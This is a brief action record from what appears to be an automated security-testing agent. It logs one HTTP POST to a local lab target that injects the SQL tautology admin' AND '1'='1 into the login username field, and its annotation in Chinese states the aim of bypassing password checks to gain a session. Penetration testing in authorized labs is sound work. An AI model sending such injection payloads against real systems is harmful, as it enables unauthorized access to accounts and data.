# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 使用SQL注入恒真条件绕过密码验证获取会话","directly_call_identifier":"login_with_sqli_bypass","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"username=admin' AND '1'='1\u0026password=anything\u0026submit=submit","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32797/index.php"},"next_movements":[{"id":"login_verify_session","op":"doing"}]}
```

